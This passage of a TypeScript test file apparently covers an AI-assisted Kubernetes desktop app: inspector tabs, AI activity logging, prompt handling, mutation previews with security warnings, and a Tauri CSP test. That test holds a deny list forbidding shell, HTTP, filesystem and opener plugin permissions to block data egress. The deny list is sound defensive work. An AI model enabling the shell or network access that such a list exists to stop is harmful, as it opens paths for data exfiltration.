                  container: null,
                  command: ['cat', '/first'],
                },
              ],
              rawMarkdown: 'Done',
              structuredModeUsed: 'markdown',
            },
            usage: null,
            durationMs: 1,
            end: 'finished',
          },
        } as unknown as AiStreamEnvelope);
        return 's';
      },
    });
    setApiClientForTesting(mock);
    const noop = () => {};
    const preview = vi.fn();
    const inspector = (target: ResourceRef | null) => (
      <ResourceInspector
        target={target}
        generation={1}
        writeModeActive
        aiAvailability="ready"
        aiTrigger={{ seq: 1, taskKind: 'diagnoseIncident', prompt: 'Why is first failing?' }}
        dock="right"
        maximized={false}
        width={540}
        height={380}
        pinned={false}
        onToggleDock={noop}
        onToggleMaximize={noop}
        onTogglePin={noop}
        onResizeWidth={noop}
        onResizeHeight={noop}
        onClose={noop}
        onPreviewMutation={preview}
      />
    );
    const openTab = (name: string) => fireEvent.click(screen.getByRole('tab', { name }));
    const { rerender } = render(inspector(pod('first')));

    expect(screen.getByLabelText('Ask AI about this resource')).toHaveValue('Why is first failing?');
    fireEvent.click(await screen.findByRole('button', { name: /Load into Exec input/i }));
    expect(await screen.findByLabelText('Command to execute in container')).toHaveValue('cat /first');
    openTab('AI');
    fireEvent.click(screen.getByRole('button', { name: /Open in YAML Editor/i }));
    expect(await screen.findByLabelText('YAML manifest editor')).toHaveValue('name: first-patched');

    // A draft can be a part of the object, unlike the YAML that the user edits
    const previewYaml = () => fireEvent.click(screen.getByRole('button', { name: 'Preview YAML apply' }));
    previewYaml();
    expect(preview.mock.lastCall![0]).toMatchObject({ mutationKind: 'patchYaml', yamlContent: 'name: first-patched' });
    fireEvent.click(screen.getByRole('button', { name: 'View' }));
    fireEvent.click(screen.getByRole('button', { name: 'Edit YAML' }));
    fireEvent.change(screen.getByLabelText('YAML manifest editor'), { target: { value: 'name: mine' } });
    previewYaml();
    expect(preview.mock.lastCall![0]).toMatchObject({ mutationKind: 'applyYaml', aiAttribution: null });

    rerender(inspector(pod('second')));
    openTab('Exec & Ports');
    expect(await screen.findByLabelText('Command to execute in container')).not.toHaveValue('cat /first');
    openTab('YAML');
    expect(screen.getByLabelText('Search YAML manifest')).toBeInTheDocument();
    expect(screen.queryByLabelText('YAML manifest editor')).not.toBeInTheDocument();
    openTab('AI');
    expect(screen.getByLabelText('Ask AI about this resource')).toHaveValue('');
  });

  it('shows what was sent and how the answer ended for an AI request in Session Activity', async () => {
    const entry: ActivityEntry = {
      id: 'new',
      timestamp: '2026-12-31T02:29:38Z',
      contextId: 'ctx-1',
      namespace: 'default',
      kind: 'AiAssistant',
      name: '127.0.0.1:11434',
      action: 'Incident Diagnosis',
      summary: 'summary line',
      outcome: 'partial',
      errorMessage: 'The answer stopped at a token limit (the output limit is 1536).',
      correlationId: 'corr-1',
      ai: {
        target: 'Pod/api-0',
        profileName: 'Local Ollama',
        model: 'qwen2.5:14b',
        endpointClass: 'loopback',
        egressPolicy: 'ask',
        pseudonymized: false,
        attachmentKinds: ['summary', 'helmDiff', 'somethingNew'],
        contextBytes: 11537,
        redactions: 7,
        durationMs: 7900,
        end: 'tokenLimit',
        usage: { promptTokens: 4023, completionTokens: 1536, totalTokens: 5559 },
        citations: 0,
      },
    };
    const noTotal = { promptTokens: 12, completionTokens: 3 };
    const helm = { ...entry, id: 'helm', action: 'Helm', ai: { ...entry.ai!, target: null, usage: noTotal } };
    const older = { ...entry, id: 'old', action: 'Question', summary: 'recorded by an older version', ai: null };
    setApiClientForTesting(buildMinimalMockApi({ listActivity: async () => [entry, helm, older] }));
    render(<ActivityView activeContext={null} />);

    const row = await screen.findByText('Incident Diagnosis');
    fireEvent.click(row);
    fireEvent.click(row);
    const details = within(screen.getByRole('region', { name: 'Selected activity details' }));
    for (const text of [
      'Pod/api-0',
      'Local · 127.0.0.1:11434',
      'Summary, Helm changes, somethingNew',
      'Stopped at a token limit',
      '7.9s',
      '4023 in / 1536 out (5559 total)',
      entry.errorMessage!,
    ]) {
      expect(details.getByText(text)).toBeInTheDocument();
    }

    fireEvent.click(screen.getByText('Helm'));
    expect(screen.getByText('12 in / 3 out')).toBeInTheDocument();
    expect(screen.queryByText('About')).not.toBeInTheDocument();

    fireEvent.click(screen.getByText('Question'));
    const olderDetails = within(screen.getByRole('region', { name: 'Selected activity details' }));
    expect(olderDetails.getByText('recorded by an older version')).toBeInTheDocument();
    fireEvent.click(olderDetails.getByRole('button', { name: 'Close activity details' }));
    expect(screen.queryByRole('region', { name: 'Selected activity details' })).not.toBeInTheDocument();
    expect(screen.getByText('Question').closest('tr')).toHaveFocus();
  });

  it('keeps keyboard focus in the table when details are closed after their row scrolled away', async () => {
    const entries = Array.from({ length: 60 }, (_, i) => ({
      id: `e${i}`,
      timestamp: new Date(Date.UTC(2026, 0, 1, 0, 60 - i)).toISOString(),
      contextId: 'ctx-1',
      namespace: null,
      kind: 'Pod',
      name: `pod-${i}`,
      action: `Action ${i}`,
      summary: 's',
      outcome: 'succeeded',
      errorMessage: null,
      correlationId: '',
    }));
    setApiClientForTesting(buildMinimalMockApi({ listActivity: async () => entries }));
    render(<ActivityView activeContext={null} />);
    fireEvent.click(await screen.findByText('Action 0'));
    // Only part of a long list is rendered, and sorting moves the newest row out of it
    fireEvent.click(screen.getByRole('button', { name: /Timestamp/ }));
    expect(screen.queryByRole('cell', { name: 'Action 0' })).not.toBeInTheDocument();
    fireEvent.click(screen.getByRole('button', { name: 'Close activity details' }));
    expect(document.activeElement).toHaveClass('data-row');
  });

  it('sends a typed question as a question, also after a diagnosis', async () => {
    const prepareSpy = vi.fn(async (_req: PrepareAiPromptRequest): Promise<PreparedPromptManifest> => {
      throw new Error('not needed here');
    });
    setApiClientForTesting(
      buildMinimalMockApi({
        prepareAiPrompt: prepareSpy,
        getResourceDetail: async () => {
          throw new Error('not needed here');
        },
      }),
    );
    const noop = () => {};
    render(
      <ResourceInspector
        target={{
          contextId: 'ctx-1',
          apiVersion: 'v1',
          kind: 'Pod',
          plural: 'pods',
          namespace: 'default',
          name: 'api-0',
          uid: 'u',
          resourceVersion: '1',
        }}
        generation={1}
        writeModeActive
        aiAvailability="ready"
        dock="right"
        maximized={false}
        width={540}
        height={380}
        pinned={false}
        onToggleDock={noop}
        onToggleMaximize={noop}
        onTogglePin={noop}
        onResizeWidth={noop}
        onResizeHeight={noop}
        onClose={noop}
        onPreviewMutation={noop}
      />,
    );
    fireEvent.click(screen.getByRole('tab', { name: 'AI' }));
    fireEvent.click(screen.getByRole('button', { name: 'Diagnose Pod' }));
    await waitFor(() => expect(prepareSpy).toHaveBeenCalledTimes(1));
    await waitFor(() => expect(screen.getByRole('button', { name: 'Prepare' })).toBeEnabled());
    expect(prepareSpy.mock.lastCall![0].taskKind).toBe('diagnoseIncident');

    const box = screen.getByLabelText('Ask AI about this resource');
    fireEvent.change(box, { target: { value: 'What does this do?' } });
    fireEvent.click(screen.getByRole('button', { name: 'Prepare' }));
    await waitFor(() => expect(prepareSpy).toHaveBeenCalledTimes(2));
    expect(prepareSpy.mock.lastCall![0]).toMatchObject({
      taskKind: 'askQuestion',
      userPrompt: 'What does this do?',
    });
  });

  it('drops a prompt that was waiting for the previous answer to stop when the session is cleared', async () => {
    let finishCancel = () => {};
    const prepareSpy = vi.fn(
      async () =>
        ({ manifestId: 'man', contextId: 'ctx-a', generation: 5, egressPolicy: 'ask' }) as PreparedPromptManifest,
    );
    setApiClientForTesting(
      buildMinimalMockApi({
        prepareAiPrompt: prepareSpy,
        sendAiPrompt: async () => 'stream-1',
        cancelAiAnalysis: () => new Promise<void>((resolve) => (finishCancel = resolve)),
      }),
    );
    const request: PrepareAiPromptRequest = {
      contextId: 'ctx-a',
      generation: 5,
      taskKind: 'explainResource',
      userPrompt: 'Explain',
      attachments: [],
    };
    const { result } = renderHook(() => useAiSession('ctx-a', 5));
    await act(async () => {
      await result.current.prepare(request);
    });
    await act(async () => {
      await result.current.sendManifest(result.current.state.manifest!);
    });
    await act(async () => {
      void result.current.prepare(request);
      void result.current.clear();
      finishCancel();
    });
    expect(prepareSpy).toHaveBeenCalledTimes(1);
    expect(result.current.state.manifest).toBeNull();
    expect(result.current.state.preparing).toBe(false);
  });

  it.each(['applyYamlPatch', 'createYaml'] as const)('previews a %s draft as a change of its fields only', (kind) => {
    const target = { contextId: 'ctx-1', kind: 'Deployment', name: 'api' } as ResourceRef;
    const preview = vi.fn();
    const draft = { kind, title: 'Raise the limit', rationale: '', target, yamlContent: 'kind: Deployment' };
    render(
      <AiAnalysisCard
        names={[]}
        title="Pod/api-0"
        streaming={false}
        streamText=""
        result={{ rawMarkdown: 'Done', drafts: [draft], citations: [] } as unknown as AiAnalysisStructuredResult}
        errorState={null}
        errorDetail={null}
        usage={null}
        durationMs={1}
        answerEnd="finished"
        onStop={() => {}}
        onRegenerate={() => {}}
        onClear={() => {}}
        onPreviewDraftMutation={preview}
      />,
    );
    fireEvent.click(screen.getByRole('button', { name: 'Preview in Mutation Dialog' }));
    expect(preview).toHaveBeenCalledWith(expect.objectContaining({ mutationKind: 'patchYaml', target }));
  });

  it('MutationPreviewDialog shows Source: AI Draft badge and security warnings', () => {
    const preview: ActionPreview = {
      previewId: 'prev-1',
      contextId: 'ctx-1',
      target: {
        contextId: 'ctx-1',
        apiVersion: 'apps/v1',
        kind: 'Deployment',
        plural: 'deployments',
        namespace: 'payments',
        name: 'checkout-api',
        uid: 'u1',
        resourceVersion: '1',
      },
      mutationKind: 'applyYaml',
      summary: "Apply YAML for Deployment 'checkout-api'",
      impactLines: ['Applies manifest'],
      diffLines: [],
      securityWarnings: ["Container 'api' sets securityContext.privileged: true."],
      dryRunPassed: true,
      dryRunMessage: 'Passed',
      rbacVerdict: { status: 'allowed' },
      writeModeActive: true,
      isNoop: false,
      requiresTypedConfirmation: true,
      blockedReason: null,
      canExecute: true,
    };

    render(
      <MutationPreviewDialog
        preview={preview}
        aiAttribution="127.0.0.1/qwen2.5"
        executing={false}
        refreshing={false}
        error={null}
        onCancel={() => {}}
        onConfirm={async () => {}}
        onRefresh={() => {}}
      />,
    );

    expect(screen.getByText(/Source: AI Draft/i)).toBeTruthy();
    expect(screen.getByText(/securityContext\.privileged: true/i)).toBeTruthy();
  });

  it('keeps Tauri CSP and capabilities strictly locked against WebView2 egress and shell/http/fs plugins', () => {
    const csp: string = tauriConf.app.security.csp;
    expect(tauriConf.app.withGlobalTauri).toBe(false);
    expect(csp).toContain('connect-src ipc: http://ipc.localhost https://ipc.localhost');
    expect(csp).toContain("img-src 'self' asset: https://asset.localhost data: blob:");
    expect(csp).not.toContain('connect-src *');
    expect(csp).not.toContain('https://api.openai.com');

    const perms: string[] = defaultCaps.permissions;
    for (const forbidden of ['http:', 'shell:', 'fs:', 'opener:']) {
      expect(perms.some((p) => p.includes(forbidden))).toBe(false);
    }
  });
});
